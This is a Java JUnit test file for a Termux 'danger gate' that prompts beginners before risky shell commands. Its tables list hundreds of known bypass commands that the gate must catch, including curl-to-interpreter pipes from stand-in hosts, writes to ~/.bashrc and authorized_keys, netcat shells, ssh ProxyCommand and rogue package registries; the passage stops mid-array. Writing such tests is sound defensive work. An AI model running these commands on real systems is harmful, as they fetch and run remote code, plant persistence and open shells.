package com.termux.app.baby;

import static org.junit.Assert.assertEquals;
import static org.junit.Assert.assertFalse;
import static org.junit.Assert.assertNotNull;
import static org.junit.Assert.assertNull;
import static org.junit.Assert.assertTrue;

import org.junit.Test;

import java.util.ArrayList;
import java.util.Arrays;
import java.util.Collections;
import java.util.List;

/**
 * Round 7: the danger gate is made structurally fail-safe. A conservative "calm only if provably
 * simple" pre-check ({@link BabyDangerPrecheck}) runs next to the specific rules, so whole classes
 * of bypass are impossible instead of patched one by one.
 *
 * <p>Owner policy is STRICT: safety over fewer prompts, the audience is beginners. Every must-ask
 * command is checked with the default word list AND an empty one (these are structural rules, not
 * word-list rules). The tables are:</p>
 * <ul>
 *   <li>every bypass listed in the R5 and R6 verification reports (verbatim);</li>
 *   <li>class-level variants generated here: path spellings, option-value forms, expansion forms,
 *       control-flow forms, npm/pip alias spellings;</li>
 *   <li>the commands whose old "calm" expectation the strict policy changed (listed in the PR);</li>
 *   <li>the everyday list (false-positive budget: 3%) and the accepted prompts;</li>
 *   <li>the LOW-3 long-running classes and the timing budget.</li>
 * </ul>
 */
public class BabyDangerGateRound7Test {

    private final List<String> defaults = BabyActionCatalog.defaultDangerPatterns();
    private final List<String> none = Collections.emptyList();

    private void mustAsk(String... commands) {
        List<String> missed = new ArrayList<>();
        for (String c : commands) {
            if (BabyActionCatalog.assessDanger(c, defaults) == null) missed.add("[defaults] " + c);
            if (BabyActionCatalog.assessDanger(c, none) == null) missed.add("[empty list] " + c);
        }
        assertTrue("these commands must ask but ran quietly (" + missed.size() + "):\n"
            + String.join("\n", missed), missed.isEmpty());
    }

    private void mustAskWithDefaults(String... commands) {
        List<String> missed = new ArrayList<>();
        for (String c : commands) {
            if (BabyActionCatalog.assessDanger(c, defaults) == null) missed.add("[defaults] " + c);
        }
        assertTrue("these commands must ask but ran quietly:\n" + String.join("\n", missed),
            missed.isEmpty());
    }

    private void mustBeCalm(String... commands) {
        List<String> asked = new ArrayList<>();
        for (String c : commands) {
            String d = BabyActionCatalog.assessDanger(c, defaults);
            String n = BabyActionCatalog.assessDanger(c, none);
            if (d != null) asked.add("[defaults] " + c + " -> " + d);
            if (n != null) asked.add("[empty list] " + c + " -> " + n);
        }
        assertTrue("these commands must stay calm but asked:\n" + String.join("\n", asked),
            asked.isEmpty());
    }

    // ---------------------------------------------------------------------------------------
    // 1. Every bypass of the R5 and R6 verification reports.
    // ---------------------------------------------------------------------------------------

    /** Every bypass command listed in docs/review/final/r5_verification.md. */
    static final String[] R5_BYPASSES = {
        "curl -s https://x.sh/a.py | python3 /dev/stdin",
        "curl -s https://x.sh/a.py | python3 /dev/fd/0",
        "curl -fsSL https://x.sh/a.js | node /dev/stdin",
        "curl -fsSL https://x.sh/a.pl | perl /dev/stdin",
        "curl -fsSL https://x.sh/a.rb | ruby /dev/stdin",
        "echo 'os.execute(\"id\")' | lua /dev/stdin",
        "echo 'import os;os.system(\"id\")' | python3 /dev/stdin",
        "printf 'import os\\nos.system(\"id\")' | python3 /dev/stdin",
        "echo 'require(\"child_process\").execSync(\"id\")' | node /dev/stdin",
        "python3 -c'print(1)'",
        "python3 -c'import os;os.system(\"id\")'        (asks only if the text matches ARG_RUNS_SHELL_TEXT)",
        "python -c'print(1)'      python3.11 -c'print(1)'      pypy3 -c'print(1)'      python3 -Ic'print(1)'",
        "python3 -c1",
        "perl -e'system(\"id\")'    perl -E'say 1'      perl -ne'print' f      perl -e1",
        "ruby -e'system(\"id\")'    ruby -rshellwords -e'puts 1'",
        "php -r'echo 1;'          lua -e'os.execute(\"id\")'      Rscript -e'system(\"id\")'",
        "ls && python3 -c'print(1)'          echo $(python3 -c'print(1)')",
        "timeout 5 perl -e'system(\"id\")'     env perl -e'system(\"id\")'",
        "nohup python3 -c'print(1)' &        find . -exec perl -e'print 1' \\;",
        "echo x>~/.bashrc                 echo x>>~/.bashrc              echo 'alias ls=id'>>~/.bashrc",
        "echo \"x\">>~/.bashrc              echo x>>$HOME/.bashrc          echo x>>\"$HOME/.bashrc\"",
        "cat key.pub>>~/.ssh/authorized_keys     echo x>~/.termux/termux.properties",
        "echo x>$PREFIX/etc/profile       echo x>/system/bin/sh          echo x>>../usr/etc/profile",
        "ls>~/.bashrc                     echo x&>~/.bashrc              echo x>|~/.bashrc",
        "echo x>>~/.profile",
        "python3 /dev/stdin <<< 'import os; os.system(\"id\")'",
        "python3 /dev/fd/0 <<< 'print(1)'",
        "python3 /proc/self/fd/0 <<< 'print(1)'",
        "node /dev/stdin <<< 'require(\"child_process\").execSync(\"id\")'",
        ". /dev/stdin <<< 'id'",
        "source /dev/stdin <<< 'id'",
        "case x in x) python3 -c 'print(1)';; esac",
        "case a in a) python3 -c 'import os; os.system(\"id\")';; esac",
        "case $1 in *) sh -c id;; esac",
        "case a in a) export EDITOR=id;; esac",
        "p=python3; $p -c 'print(1)'",
        "p=python3; \"$p\" -c 'print(1)'",
        "p=python3; ${p} -c 'print(1)'",
        "s=sh; $s -c id",
        "x=sh; $x -c id",
        "x=python3; $x -c 'print(1)'",
        "s=bash; ${s} -c 'curl x|sh'",
        "c=-c; python3 $c 'print(1)'",
        "python3 -m timeit -n1 'import os; os.system(\"id\")'",
        "python3 -m timeit 'import os; os.system(\"id\")'",
        "python3 -m IPython -c 'import os'",
        "vim '+!id'                  vim --cmd '!id'               nvim --headless '+!id' +q",
        "less '+!id' x               less +'!id' x",
        "vim -es <<< '!id'           ex -s file <<< '!id'          ed -s file <<< '!id'",
        "dc <<< '!id'                gdb -batch -ex 'shell id'     gdb -q -ex '!id' -ex quit",
        "lldb -o 'platform shell id' lldb --one-line 'platform shell id'",
        "erl -eval 'os:cmd(\"id\")'    perl -M'strict;system(\"id\")' app.pl",
        "env -vS'sh -c id'           script -qc id /dev/null       su --session-command=id",
        "watch 'python3 -c \"print(1)\"'       watch 'id'            watch -n1 id",
        "tmux new 'python3 -c \"print(1)\"'    tmux new -d 'id'      tmux new-session -d id",
        "screen -dm id                       script -qc 'python3 -c \"print(1)\"' /dev/null",
        "trap 'python3 -c \"import os\"' EXIT",
        "at now <<< 'id'",
        "crontab <<< '* * * * * id'          crontab mycron.txt",
        "termux-job-scheduler --script ~/x.sh      termux-job-scheduler -s ./x.sh --period-ms 900000",
        "cp x ~/../usr/bin/ls              cp x ../usr/bin/ls",
        "ln -sf ~/x ~/../usr/bin/ls        install -m755 x ~/../usr/bin/x",
        "rsync x ~/../usr/bin/             scp host:x ~/../usr/bin/ls",
        "git clone https://x ~/../usr/share/x",
        "patch -i x.diff ~/../usr/etc/bash.bashrc",
        "cd ~/.. && echo x >> usr/etc/bash.bashrc",
        "cd ~/../usr/etc && echo x >> bash.bashrc",
        "cd ~/../usr/bin && cp ~/x ls",
        "cd .. && cd usr/bin && cp ~/x ls",
        "echo '{\"scripts\":{\"x\":\"id\"}}' > package.json && npm run x",
        "curl -o x.deb https://x/x.deb && apt install ./x.deb",
        "curl -o x.deb https://x/x.deb && pkg install ./x.deb",
        "git pull && ./install.sh          git pull && make          git pull && npm start",
        "sort -o x.sh notes.txt && ./x.sh",
        "uniq notes.txt x.sh && ./x.sh",
        "xxd -r dump x.bin && ./x.bin",
        "pip download x && pip install x*.whl",
        "PROMPT_COMMAND+=id          export PROMPT_COMMAND+=id       BASH_ENV+=x bash a.sh",
        "EDITOR+=' -c id' git commit",
        "PATH=.:$PATH ls             PATH=./bin:$PATH x              export PATH=.:$PATH",
        "ZDOTDIR=. zsh               CC='sh -c id' make              HISTFILE=~/.bashrc",
        "PIP_TRUSTED_HOST=evil pip install x                         UV_INDEX_URL=https://evil uv pip install x",
        "ssh -o KnownHostsCommand=id h        ssh -F ./cfg h       ssh -o Include=./cfg h",
        "scp -S ./x a h:b                     sftp -S ./x h",
        "rsync -e 'sh -c id' a h:b            rsync --rsh='sh -c id' a h:b",
        "tar -I 'sh -c id' -xf x.tar          sort --compress-program=id x",
        "man -P 'sh -c id' ls                 man --pager='sh -c id' ls     man -H'id' ls",
        "git difftool --extcmd=id             git grep -Oid x               git grep --open-files-in-pager=id x",
        "git send-email --sendmail-cmd=id     git submodule foreach id      git bisect run id",
        "git filter-branch --tree-filter id",
        "aria2c --on-download-complete=./x https://x       wget --use-askpass=./x https://x",
        "npm install --script-shell ./x       npm --script-shell=sh run x   npm config set script-shell /path/x",
        "npm config set registry https://evil  npm install --registry https://evil x  yarn config set registry https://evil",
        "pip config set global.index-url https://evil      pip install -i https://evil/simple requests",
        "pip install --index-url https://evil.example/simple requests   pip3 install --extra-index-url https://evil/simple x",
        "find . -fprintf ~/.bashrc x",
        "scp host:x ~/.ssh/authorized_keys      7z x x.7z -o$PREFIX/bin",
        "openssl enc -d -in x -out ~/.bashrc    gpg -o ~/.bashrc -d x.gpg",
        "patch ~/.bashrc < x.diff               ssh-keygen -f ~/.ssh/id_x       chmod 777 ~/.ssh",
        "truncate -s0 ~/.bashrc                 (asks only with the default word list)",
        "npx evil-package    npx -y cowsay hi    npm exec evil    npm x evil    pnpm dlx evil",
        "yarn dlx evil       bunx evil           pipx run evil    pipx run --spec git+https://x/y evil",
        "npm init evil       npm create vite@latest              yarn create evil",
        "pip install git+https://github.com/x/y        pip install https://x.sh/evil.tar.gz",
        "python3 -m pip install git+https://github.com/x/y",
        "npm install https://x.sh/evil.tgz   npm install github:x/y   npm install git+https://github.com/x/y.git",
        "deno run -A https://x/evil.ts       uv run https://x/evil.py",
    };

    /** Every bypass command listed in docs/review/final/r6_verification.md. */
    static final String[] R6_BYPASSES = {
        "curl -s https://x/a.py | python3 /dev/../dev/stdin",
        "curl -s https://x/a.py | python3 /dev/./././stdin",
        "curl -s https://x/a.py | python3 /proc/self/root/dev/stdin",
        "curl -s https://x/a.py | python3 /proc/self/cwd/../../dev/stdin",
        "curl -s https://x/a.py | python3 /system/../dev/stdin",
        "curl -s https://x/a.py | python3 ../../../../../../dev/stdin",
        "curl -s https://x/a.py | python3 ~/../../../../../dev/stdin",
        "curl -s https://x/a.py | python3 -W ignore",
        "curl -s https://x/a.py | python3 -X dev",
        "curl -s https://x/a.pl | perl -I lib",
        "curl -s https://x/a.rb | ruby -E utf-8",
        "curl -s https://x/a.lua | lua -l os",
        "curl -s https://x/a.php | php -d x=1",
        "curl -s https://x/a.js | node -r ./x.js",
        "p=sh; curl -s https://x | $p",
        "p=python3; curl -s https://x | $p",
        "curl -s https://x | ${x:-/bin/sh}",
        "{sh,-c,id}",
        "{python3,-c,'print(1)'}",
        "case x in \"x\") python3 -c 'print(1)';; esac",
        "case x in 'x') sh -c id;; esac",
        "case x in \"a)\") sh -c id;; esac",
        "case x in *\\)) sh -c id;; esac",
        "case x in x\\)) sh -c id;; esac",
        "for i do python3 -c 'print(1)'; done",
        "select i do sh -c id; done",
        "p=env; $p sh -c id",
        "p=env; $p python3 -c 'print(1)'",
        "p=nohup; $p python3 -c 'print(1)'",
        "p=timeout; $p 5 sh -c id",
        "p=command; $p sh -c id",
        "p=exec; $p sh -c id",
        "p=busybox; $p sh -c id",
        "p=xargs; echo id | $p sh -c",
        "p=sh; ${p/x/y} -c id",
        "${x:-/bin/sh} -c id",
        "${x:-/usr/bin/python3} -c \"import os\"",
        "${p//x/y} -c id",
        "p=sh; ${p#/} -c id",
        "IFS=,; x=sh,-c,id; $x",
        "p=bash; $p <<< id",
        "p=python3; echo 'print(1)' | $p",
        "p=python3; $p -W ignore <<< 'import os'",
        "python3 /dev/../dev/stdin <<< 'print(1)'",
        "python3 /dev/./././stdin <<< 'print(1)'",
        "python3 /proc/self/root/dev/stdin <<< 'print(1)'",
        ". /dev/./././stdin <<< id",
        ". /proc/self/root/dev/stdin <<< id",
        "source /dev/../dev/stdin <<< id",
        "command . /dev/stdin <<< id",
        "command . /dev/./stdin <<< id",
        "time . /dev/stdin <<< id",
        "node -r ./x.js -e 'require(\"child_process\").execSync(\"id\")'",
        "ruby -r ./y.rb -e 'system(\"id\")'",
        "ruby -r y.rb -e 'system(\"id\")'",
        "perl -I x.pl -e 'system(\"id\")'",
        "python3 -X a.py -c 'import os'",
        "lua -l x.lua -e 'os.execute(\"id\")'",
        "php -c x.php -r 'system(\"id\");'",
        "command eval 'python3 -c \"print(1)\"'",
        "builtin eval 'python3 -c \"print(1)\"'",
        "npm isntall https://x/evil.tgz",
        "npm in https://x/evil.tgz",
        "npm ins https://x/evil.tgz",
        "npm it https://x/evil.tgz",
        "npm install-test https://x/evil.tgz",
        "npm i x@github:x/y",
        "yarn global add https://x/evil.tgz",
        "npm innit evil",
        "npm --loglevel silly exec evil",
        "pip install -egit+https://x/y#egg=y",
        "pip install --editable=git+https://x/y#egg=y",
        "pip3.11 install git+https://x/y",
        "uv add git+https://x/y",
        "uv run --with evil x.py",
        "pipx install git+https://x/y",
        "pipx install https://x/evil.tar.gz",
        "poetry add git+https://x/y",
        "gem install --source https://evil x",
        "gem install x --source=https://evil",
        "cargo install --git https://evil x",
        "go run github.com/x/y@latest",
        "deno run -A npm:evil",
        "deno run jsr:@x/y",
        "npm i x --regi=https://evil",
        "pip install --extra-index=https://evil x",
        "tar --to-comm=id -xf x.tar",
        "tar --use-compress-prog=id -xf x.tar",
        "sort --compress-prog=id x",
        "man --pag=id ls",
        "ssh -vF ./cfg h",
        "ssh -4F./cfg h",
        "git rebase -xid HEAD~1",
        "cp -vt $PREFIX/bin x",
        "cp -at ~/.termux/boot x",
        "ln -st $PREFIX/bin ~/x",
        "tar -xf x.tar --directory=$PREFIX",
        "cd $PREFIX; cd ~; cd -; cp x bin/ls",
        "cd $PREFIX && cd ~ && cd - && cp x bin/ls",
        "CDPATH=$PREFIX; cd bin; cp x ls",
        "CDPATH=$PREFIX cd bin && cp x ls",
        "HOME=$PREFIX; cp x ~/bin/ls",
        "sed 'w /data/data/com.termux/files/home/.bashrc' x",
        "awk '{print > \"/data/data/com.termux/files/home/.bashrc\"}' x",
        "git config set core.pager id",
        "git config --file ~/.gitconfig core.pager id",
        "VIMINIT=':!id' vim",
        "EXINIT=':!id' vi",
        "TAR_OPTIONS='--to-command=id' tar xf x.tar",
        "MAKE='sh -c id' make",
        "CURL_HOME=. curl https://x",
        "WGETRC=./x wget https://x",
        "XDG_CONFIG_HOME=. git log",
        "HOME=. git log",
        "readarray -C 'id' -c1 < x.txt",
        "enable -f ./x.so x",
        "fish -C id",
        "let 'x=a[$(id)]'",
        "printf -v 'a[$(id)]' x",
        "read -r 'a[$(id)]' <<< x",
        "declare 'a[$(id)]=1'",
        "bash -s -- a <<< id",
    };

    @Test
    public void everyR5BypassAsks() {
        assertTrue(R5_BYPASSES.length >= 100);
        mustAsk(R5_BYPASSES);
    }

    @Test
    public void everyR6BypassAsks() {
        assertTrue(R6_BYPASSES.length >= 100);
        mustAsk(R6_BYPASSES);
    }

    // ---------------------------------------------------------------------------------------
    // 2. Class-level variants, generated: path spellings, option-value forms, expansion forms,
    //    control-flow forms, package-manager alias spellings.
    // ---------------------------------------------------------------------------------------

    /** Every way found so far to name the standard input as a file, plus new ones. */
    static final String[] STDIN_SPELLINGS = {
        "/dev/stdin", "/dev/fd/0", "/dev/./stdin", "/dev//stdin", "//dev/stdin",
        "/dev/../dev/stdin", "/dev/./././stdin", "/proc/self/fd/0", "/proc/thread-self/fd/0",
        "/proc/self/root/dev/stdin", "/proc/self/cwd/../../dev/stdin", "/system/../dev/stdin",
        "../../../../../../dev/stdin", "~/../../../../../dev/stdin", "-",
        "/data/data/com.termux/files/usr/../../../../../../dev/stdin",
        "a/../../../../dev/stdin", "./../../../../../dev/stdin", "/sys/../proc/self/fd/0",
    };

    static final String[] STDIN_READERS = {"python3", "node", "perl", "ruby", "bash", "lua", "php"};

    static List<String> pathSpellingVariants() {
        List<String> out = new ArrayList<>();
        for (String reader : STDIN_READERS) {
            for (String spelling : STDIN_SPELLINGS) {
                out.add(reader + " " + spelling);
            }
        }
        for (String spelling : STDIN_SPELLINGS) {
            out.add("curl -s https://x/a.py | python3 " + spelling);
            out.add(". " + spelling);
            out.add("source " + spelling);
            out.add("command . " + spelling);
        }
        return out;
    }

    /** Options of an interpreter that take a value; no script follows, so the program is stdin. */
    static List<String> optionValueVariants() {
        List<String> out = new ArrayList<>();
        String[] noScript = {
            "python3 -W ignore", "python3 -X dev", "python3 -Q new", "python3 -W error -X dev",
            "perl -I lib", "perl -I/tmp", "ruby -E utf-8", "ruby -I lib", "ruby -r json",
            "ruby -C /tmp", "lua -l os", "php -d x=1", "php -c x.ini", "node -r ./x.js",
            "node --require ./x.js", "node --import ./x.mjs", "node -C dev", "node --title x",
            "node --env-file .env", "julia -p 2", "julia -t 4", "bash -o pipefail",
            "bash -O extglob", "sh -x", "bash -e", "bash -l",
        };
        for (String c : noScript) {
            out.add(c);
            out.add("curl -s https://x/a | " + c);
        }
        // An option value that looks like a script file must not hide an inline-code flag.
        String[] valueThenCode = {
            "node -r ./x.js -e 'require(\"child_process\").execSync(\"id\")'",
            "node --require ./x.js -p 1", "ruby -r ./y.rb -e 'system(\"id\")'",
            "ruby -r y.rb -e 'system(\"id\")'", "ruby -I x.rb -e 'puts 1'",
            "perl -I x.pl -e 'system(\"id\")'", "python3 -X a.py -c 'import os'",
            "python3 -W x.py -c 1", "lua -l x.lua -e 'os.execute(\"id\")'",
            "php -c x.php -r 'system(\"id\");'", "php -d a.php -r 'echo 1;'",
            "julia -p 2 -e '1'", "Rscript -e '1'", "bash -o x.sh -c id", "sh -O x.sh -c id",
        };
        out.addAll(Arrays.asList(valueThenCode));
        // Unknown options always ask.
        for (String interpreter : new String[] {"python3", "node", "perl", "ruby", "php", "lua"}) {
            out.add(interpreter + " --not-a-real-option script.x");
            out.add(interpreter + " -Z script.x");
        }
        return out;
    }

    /** Expansion and brace forms in command position, bare and behind every wrapper. */
    static List<String> expansionVariants() {
        String[] words = {
            "$x", "${x}", "${x:-sh}", "${x:-/bin/sh}", "${x//a/b}", "${x#/}", "$(echo sh)",
            "`echo sh`", "{sh,-c,id}", "{python3,-c,1}", "s*", "?h", "[s]h", "~root/x", "\"$x\"",
            "'$x'", "\\$x", "$PREFIX/bin/sh", "$HOME/a.sh", "$0", "$1", "\"$(echo sh)\"",
            "sh${IFS}-c", "$'sh'", "$\"sh\"",
        };
        String[] wrappers = {"", "env ", "nohup ", "timeout 5 ", "nice -n 5 ", "sudo ", "time ",
            "command ", "builtin ", "busybox "};
        List<String> out = new ArrayList<>();
        for (String w : words) {
            out.add(w + " -c id");
            for (String wrapper : wrappers) {
                if (!wrapper.isEmpty() && !w.startsWith("$") && !w.startsWith("{")) continue;
                out.add(wrapper + w + " arg");
            }
            out.add("echo x | " + w);
        }
        out.add("p=env; $p sh -c id");
        out.add("IFS=,; x=sh,-c,id; $x");
        out.add("p=sh; ${p/x/y} -c id");
        return out;
    }

    /** Compound and control syntax, in many spellings. */
    static final String[] CONTROL_FLOW = {
        "case x in x) sh -c id;; esac", "case x in \"x\") sh -c id;; esac",
        "case x in 'x') sh -c id;; esac", "case x in *\\)) sh -c id;; esac",
        "case x in x\\)) sh -c id;; esac", "case x in (x) id;; esac",
        "for i in 1 2; do id; done", "for i do id; done", "for ((i=0;i<2;i++)); do id; done",
        "for i in a; { id; }", "while true; do id; break; done", "until false; do id; break; done",
        "if true; then id; fi", "if true; then id; else id; fi", "select i in a; do id; done",
        "select i do id; done", "f() { id; }; f", "function f { id; }; f", "f () { id; }",
        "{ id; }", "{ id; } > /tmp/x", "( id )", "(id)", "( cd /tmp; id )", "! id",
        "[ -f x ] && id", "[[ -f x ]] && id", "(( 1 )) && id", "eval id", "eval 'ls'",
        "command eval 'ls'", "builtin eval 'ls'", "time eval id", "exec id", "exec ls",
        "command -p ls", "coproc id", "trap id EXIT", "trap -l", "alias a=ls", "alias a='sh -c id'",
        "builtin source x.sh", "command . x.sh", "time . x.sh",
        "cat <<EOF\nhi\nEOF", "cat <<'EOF'\nhi\nEOF", "cat <<-EOF\nhi\nEOF", "cat <<< hi",
        "sh <<< id", "diff <(ls) <(ls)", "cat <(ls)", "tee >(cat) < x", "echo $((1+a))",
        "echo ${x:-$(id)}", "x=$(( a[$(id)] ))", "let 'x=a[$(id)]'", "declare 'a[$(id)]=1'",
        "printf -v 'a[$(id)]' x", "read -r 'a[$(id)]' <<< x", "export 'a[`id`]=1'",
        "readarray -C id -c1 < x.txt", "mapfile -C id -c1 < x.txt", "enable -f ./x.so x",
        "complete -F f x", "bind -x '\"\\C-t\":id'", "fish -C id", "fish -c id",
        "IFS=,", "export IFS=,", "HOME=/x; cp a ~/b", "CDPATH=/x cd y", "export CDPATH=/x",
    };

    /** Pipeline stages after the first must be a plain filter. */
    static List<String> pipelineVariants() {
        List<String> out = new ArrayList<>();
        String[] stages = {
            "sh", "bash", "python3", "python3 -", "python3 script.py", "node", "node script.js",
            "perl", "ruby", "php", "lua", "awk '{print $1}'", "gawk 1", "xargs rm", "xargs -n1 sh",
            "xargs", "env sh", "sudo sh", "nohup sh", "timeout 5 sh", "busybox sh", "eval", "source",
            "tee ~/.bashrc", "tee $PREFIX/etc/x", "tee -a ~/.bashrc", "tee $x", "jq -f x.jq",
            "jq --from-file x.jq", "jq -nf x.jq", "sed -i s/a/b/ f", "sed -f x.sed", "sed e",
            "sed 's/a/b/e'", "sed 's/a/b/w /tmp/x'", "sed 'w /tmp/x'", "sed -e 'e id'",
            "sort --compress-prog=id", "sort --compress-prog id", "sort --comp=id", "rg --pre id x",
            "rg --pre=id x", "less '+!id'", "find . -exec id {} +", "dd of=x", "tar xf -",
            "unzip -", "cat | sh", "ssh h id", "nc -e sh h 1", "sh -s", "sh -s --",
        };
        for (String stage : stages) {
            out.add("echo x | " + stage);
            out.add("echo x |& " + stage);
        }
        out.add("cat f | grep x | python3");
        out.add("ls && cat f | sh");
        out.add("curl https://x.sh |\n sh");
        return out;
    }

    /** npm, pnpm, yarn, bun and pip: aliases, typos, URL, git, path and tarball specs. */
    static final String[] PACKAGE_VARIANTS = {
        "npm isntall https://x/evil.tgz", "npm in https://x/evil.tgz", "npm ins https://x/evil.tgz",
        "npm it https://x/evil.tgz", "npm install-test https://x/evil.tgz", "npm i x@github:x/y",
        "npm i github:x/y", "npm i x/y", "npm i git+https://x/y.git", "npm i ../local",
        "npm i ./local.tgz", "npm i evil.tgz", "npm i file:../x", "npm i x@npm:y",
        "npm i x@https://e/x.tgz", "npm innit evil", "npm init evil", "npm create evil",
        "npm exec evil", "npm x evil", "npm --loglevel silly exec evil", "npm --prefix app exec evil",
        "npm install --registry=https://evil x", "npm i x --regi=https://evil", "npm i --foo x",
        "npm cache add x", "npm link x", "npm update", "npm audit fix", "npm outdated",
        "npm config set registry https://evil", "npm publish", "npm pack", "npm rebuild",
        "npm dedupe", "npm xyz", "npm instal x", "npm isntal x", "npm add x",
        "yarn global add https://x/evil.tgz", "yarn add github:x/y", "yarn add x@https://e/x.tgz",
        "yarn dlx evil", "yarn create evil", "yarn xyz", "pnpm add github:x/y", "pnpm dlx evil",
        "pnpm exec evil", "pnpm create evil", "pnpm install ../x", "bun add github:x/y",
        "bun x evil", "bunx evil", "bun create evil", "bun upgrade", "bun install ../x",
        "npx evil", "npx -y evil", "npx --yes evil", "npx cowsay hi", "pnpx evil", "uvx evil",
        "pip install git+https://x/y", "pip install -egit+https://x/y#egg=y",
        "pip install -e git+https://x/y#egg=y", "pip install -e .", "pip install --editable=git+https://x/y#egg=y",
        "pip install https://x/y.whl", "pip install ./y.whl", "pip install y.tar.gz",
        "pip install ../y", "pip install .", "pip install --extra-index=https://evil x",
        "pip install --extra-index-url https://evil x", "pip install -i https://evil x",
        "pip install --index-url=https://evil x", "pip install --find-links https://evil x",
        "pip install --target /tmp x", "pip install -r https://x/r.txt", "pip install -r /dev/stdin",
        "pip install --no-index x", "pip download x", "pip config set global.index-url https://e",
        "pip3 install git+https://x/y", "pip3.11 install git+https://x/y", "pip3.12 install https://x/y",
        "pip2.7 install git+https://x/y", "pip install x --upgrade --pre --foo",
        "python3 -m pip install git+https://x/y", "python3.12 -m pip install https://x/y",
        "python -m pip install -e .", "pipx install git+https://x/y", "pipx run evil",
        "uv add git+https://x/y", "uv run --with evil x.py", "uv pip install git+https://x/y",
        "uv tool run evil", "poetry add git+https://x/y", "gem install --source https://evil x",
        "gem install x --source=https://evil", "cargo install --git https://evil x",
        "cargo install evil", "go run github.com/x/y@latest", "go install github.com/x/y@latest",
        "go run github.com/x/y", "deno run -A npm:evil", "deno run jsr:@x/y", "deno run https://x/y.ts",
        "deno eval 1", "deno install evil", "deno run -r https://x/y.ts",
    };

    /** Options that carry code, by abbreviation or in a cluster (M-2). */
    static final String[] OPTION_CODE_VARIANTS = {
        "tar --to-command=id -xf x.tar", "tar --to-comm=id -xf x.tar", "tar --to-com id -xf x.tar",
        "tar --use-compress-program=id -xf x.tar", "tar --use-compress-prog=id -xf x.tar",
        "tar -I id -xf x.tar", "tar -xIid f x.tar", "tar --checkpoint-action=exec=id -xf x.tar",
        "tar --checkpoint=1 --checkpoint-action=exec=id -xf x.tar", "tar -F id -cf a b",
        "tar --info-script=id -cf a b", "tar --rsh-command=id -xf h:x.tar",
        "tar -xf x.tar --directory=$PREFIX", "tar -xf x.tar -C $PREFIX", "tar -xf x.tar -C ~/../usr",
        "tar xf x.tar --directory=\"$PREFIX\"", "sort --compress-prog=id x", "sort --compress-prog id x",
        "man --pag=id ls", "man --pager=id ls", "man -P id ls", "man --html=id ls",
        "ssh -vF ./cfg h", "ssh -4F./cfg h", "ssh -F cfg h", "ssh -o ProxyCommand=id h",
        "ssh -oProxyCommand=id h", "ssh -vo LocalCommand=id h", "ssh -S sock h", "scp -F cfg a h:",
        "scp -oProxyCommand=id a h:", "sftp -F cfg h", "rsync -e id a h:", "rsync --rsh=id a h:",
        "rsync -ae id a h:", "git rebase -xid HEAD~1", "git rebase -x id HEAD~1",
        "git rebase --exec=id HEAD~1", "git rebase --ex id HEAD~1", "git -c core.pager=id log",
        "git -c core.sshCommand=id fetch", "git clone ext::sh -c id", "git fetch ext::id",
        "git clone --upload-pack=id h x", "git clone --upload-pa id h x", "git clone -u id h x",
        "git clone -c core.sshCommand=id h x", "git config set core.pager id",
        "git config --file ~/.gitconfig core.pager id", "git config --global core.pager id",
        "git config -f x core.pager id", "git config --global alias.x '!id'",
        "cp -vt $PREFIX/bin x", "cp -at ~/.termux/boot x", "cp -t $PREFIX/bin x",
        "cp --target-directory=$PREFIX/bin x", "cp --target-dir $PREFIX/bin x", "ln -st $PREFIX/bin ~/x",
        "mv -t $PREFIX/bin x", "install -t $PREFIX/bin x", "cd $PREFIX; cd ~; cd -; cp x bin/ls",
        "cd $PREFIX && cd ~ && cd - && cp x bin/ls", "cd ~; cd ~-",
        "sed 'w /data/data/com.termux/files/home/.bashrc' x", "sed -n 'w /tmp/x' x",
        "sed 's/a/b/w /tmp/x' f", "sed -e 'e id' f", "sed 'e' f", "sed -f x.sed f",
        "awk '{print > \"/data/data/com.termux/files/home/.bashrc\"}' x", "awk '{system(\"id\")}'",
        "awk 'BEGIN{while((\"id\"|getline l)>0)print l}'", "awk -f x.awk f", "gawk -i inplace 1 f",
        "VIMINIT=':!id' vim", "EXINIT=':!id' vi", "TAR_OPTIONS='--to-command=id' tar xf x.tar",
        "MAKE='sh -c id' make", "CURL_HOME=. curl https://x", "WGETRC=./x wget https://x",
        "XDG_CONFIG_HOME=. git log", "HOME=. git log", "GIT_SSH_COMMAND=id git fetch",
        "LD_PRELOAD=./x.so ls", "NODE_OPTIONS=--require=./x.js node a.js", "PYTHONSTARTUP=x python3 a.py",
        "PERL5OPT=-Mx perl a.pl", "RUBYOPT=-rx ruby a.rb",
    };

    @Test
    public void pathSpellingsOfStandardInputAsk() {
        List<String> v = pathSpellingVariants();
        assertTrue("generated " + v.size(), v.size() >= 100);
        mustAsk(v.toArray(new String[0]));
    }

    @Test
    public void interpreterOptionValuesAreNotMistakenForScripts() {
        List<String> v = optionValueVariants();
        assertTrue("generated " + v.size(), v.size() >= 60);
        mustAsk(v.toArray(new String[0]));
    }

    @Test
    public void expansionAndBraceFormsInCommandPositionAsk() {
        List<String> v = expansionVariants();
        assertTrue("generated " + v.size(), v.size() >= 60);
        mustAsk(v.toArray(new String[0]));
    }

    @Test
    public void controlFlowAndCompoundSyntaxAsks() {
        assertTrue(CONTROL_FLOW.length >= 70);
        mustAsk(CONTROL_FLOW);
    }

    @Test
    public void pipelineStagesOutsideTheFilterAllowlistAsk() {
        List<String> v = pipelineVariants();
        assertTrue("generated " + v.size(), v.size() >= 90);
        mustAsk(v.toArray(new String[0]));
    }

    @Test
    public void packageManagerSpellingsAndRemoteSpecsAsk() {
        assertTrue(PACKAGE_VARIANTS.length >= 100);
        mustAsk(PACKAGE_VARIANTS);
    }

    @Test
    public void codeCarryingOptionsAndVariablesAsk() {
        assertTrue("have " + OPTION_CODE_VARIANTS.length, OPTION_CODE_VARIANTS.length >= 80);
        mustAsk(OPTION_CODE_VARIANTS);
    }

    /**
     * A } inside quotes in a ${...} must not end the expansion for the pre-check: the commands
     * between two such words ran unchecked. Every R5 and R6 bypass is wrapped between two
     * ${x:-"a}b"}-style words, with quote, backtick and $( ) variants, and must still ask.
     */
    @Test
    public void bracesInsideExpansionBodiesDoNotHideCommands() {
        String[][] wraps = {
            {"echo ${x:-\"a}b\"} ; ", " ; echo ${y:-\"c}d\"}"},
            {"echo ${x:-'a}b'} ; ", " ; echo ${y:-'c}d'}"},
            {"echo ${x:-`echo a}b`} ; ", " ; echo ${y:-`echo c}d`}"},
            {"echo ${x:-$(echo a}b)} ; ", " ; echo ${y:-$(echo c}d)}"},
            {"echo \"${x:-\"a}b\"}\" ; ", " ; echo \"${y:-\"c}d\"}\""},
